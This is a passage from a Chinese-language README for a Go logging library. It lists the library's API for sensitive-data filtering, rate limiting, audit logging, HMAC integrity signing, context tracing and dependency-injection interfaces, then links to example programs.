filter.AddPattern(pattern string) error
filter.AddPatterns(patterns ...string) error
filter.ClearPatterns()
filter.PatternCount() int
filter.Enable() / filter.Disable()
filter.IsEnabled() bool
filter.GetFilterStats() FilterStats
filter.WaitForGoroutines(timeout time.Duration) bool
filter.Close() bool

// 速率限制
dd.DefaultRateLimitConfig() *RateLimitConfig
// 字段: MaxMessagesPerSecond, MaxBytesPerSecond, BurstSize,
//       Strategy, SamplingRate
// 策略: RateLimitStrategyDrop（默认）, Sample, Throttle
```

### 审计与完整性 API

```go
// 审计
dd.DefaultAuditConfig() AuditConfig
dd.NewAuditLogger(cfg AuditConfig) (*AuditLogger, error)
dd.VerifyAuditEvent(entry string, signer *IntegritySigner) *AuditVerificationResult

auditLogger.Log(event AuditEvent)
auditLogger.LogSensitiveDataRedaction(pattern, field, message string)
auditLogger.LogRateLimitExceeded(message string, metadata map[string]any)
auditLogger.LogSecurityViolation(violationType, message string, metadata map[string]any)
auditLogger.LogReDoSAttempt(pattern, message string)
auditLogger.LogIntegrityViolation(message string, metadata map[string]any)
auditLogger.LogPathTraversalAttempt(path, message string)
auditLogger.Stats() AuditStats
auditLogger.Close() error

// 完整性
integrityCfg, err := dd.DefaultIntegrityConfigSafe() // 自动生成密钥
signer, err := dd.NewIntegritySigner(integrityCfg)
signer.Sign(message string) string
signer.SignFields(message string, fields []Field) string
signer.Verify(entry string) (*LogIntegrity, error)
signer.GetSequence() uint64
signer.ResetSequence()
signer.Stats() IntegrityStats
```

### 输出目标辅助函数

| 辅助函数 | 说明 |
|---------|------|
| `dd.ConsoleOutput()` | 标准输出 |
| `dd.FileOutput(path)` | 带轮转的文件输出 |
| `dd.CustomOutput(w)` | 自定义 io.Writer |

### Context 函数

```go
// 设置 context 值
dd.WithTraceID(ctx context.Context, id string) context.Context
dd.WithSpanID(ctx context.Context, id string) context.Context
dd.WithRequestID(ctx context.Context, id string) context.Context

// 获取 context 值
dd.GetTraceID(ctx context.Context) string
dd.GetSpanID(ctx context.Context) string
dd.GetRequestID(ctx context.Context) string
```

### 依赖注入接口

```go
// CoreLogger - 基础日志方法
type CoreLogger interface {
    Debug/Info/Warn/Error/Fatal(args ...any)
    Debugf/Infof/Warnf/Errorf/Fatalf(format string, args ...any)
    DebugWith/InfoWith/WarnWith/ErrorWith/FatalWith(msg string, fields ...Field)
    WithFields(fields ...Field) *LoggerEntry
    WithField(key string, value any) *LoggerEntry
}

// LevelLogger - 增加级别管理
type LevelLogger interface {
    CoreLogger
    GetLevel() LogLevel
    SetLevel(level LogLevel) error
    IsLevelEnabled(level LogLevel) bool
    IsDebugEnabled() bool  // + IsInfoEnabled, IsWarnEnabled, IsErrorEnabled, IsFatalEnabled
}

// ConfigurableLogger - 增加 Writer、生命周期和配置方法
type ConfigurableLogger interface {
    CoreLogger
    GetLevel() LogLevel
    SetLevel(level LogLevel) error
    AddWriter(writer io.Writer) error
    RemoveWriter(writer io.Writer) error
    WriterCount() int
    Flush() error
    Close() error
    IsClosed() bool
    SetSecurityConfig(config *SecurityConfig)
    GetSecurityConfig() *SecurityConfig
    SetWriteErrorHandler(handler WriteErrorHandler)
    AddContextExtractor(extractor ContextExtractor) error
    SetContextExtractors(extractors ...ContextExtractor) error
    GetContextExtractors() []ContextExtractor
    AddHook(event HookEvent, hook Hook) error
    SetHooks(registry *HookRegistry) error
    GetHooks() *HookRegistry
    SetSampling(config *SamplingConfig)
    GetSampling() *SamplingConfig
}

// LogProvider - 完整接口，用于依赖注入和测试（包含 Print/Text/JSON 调试方法）
type LogProvider interface {
    // 包含所有 CoreLogger, LevelLogger, ConfigurableLogger 方法
    // 加调试工具: Print/Println/Printf, Text/Textf, JSON/JSONF
    // 加过滤协程监控: ActiveFilterGoroutines/WaitForFilterGoroutines
}

// 在服务中使用:
type Service struct {
    logger dd.LogProvider
}
```

---

## 示例代码

查看 [examples](examples) 目录获取完整可运行示例
（每个示例为独立包，随 `go build ./...` 一并编译验证）：

| 示例 | 说明 |
|------|------|
| [01_quick_start](examples/01_quick_start/main.go) | 5 分钟快速入门 |
| [02_structured_logging](examples/02_structured_logging/main.go) | 类型安全字段，WithFields |
| [03_configuration](examples/03_configuration/main.go) | 配置 API、预设配置、轮转 |
| [04_security](examples/04_security/main.go) | 过滤、安全等级、限流 |
| [05_writers](examples/05_writers/main.go) | 文件、轮转、缓冲、多 Writer |
| [06_context_hooks](examples/06_context_hooks/main.go) | 追踪、钩子(含 OnRotate) |
| [07_convenience](examples/07_convenience/main.go) | Print 族、默认 logger、错误处理 |
| [08_production](examples/08_production/main.go) | 生产环境模式 |
| [09_advanced](examples/09_advanced/main.go) | 采样、验证、Fatal 处理器 |
| [10_audit_integrity](examples/10_audit_integrity/main.go) | 审计、完整性、逐行 HMAC 签名 |
| [11_testing](examples/11_testing/main.go) | 使用 LoggerRecorder 测试 |

直接运行任意示例（无需构建标签）：

```bash
go run ./examples/01_quick_start
```

---

## 许可证

MIT 许可证 - 详见 [LICENSE](LICENSE) 文件。
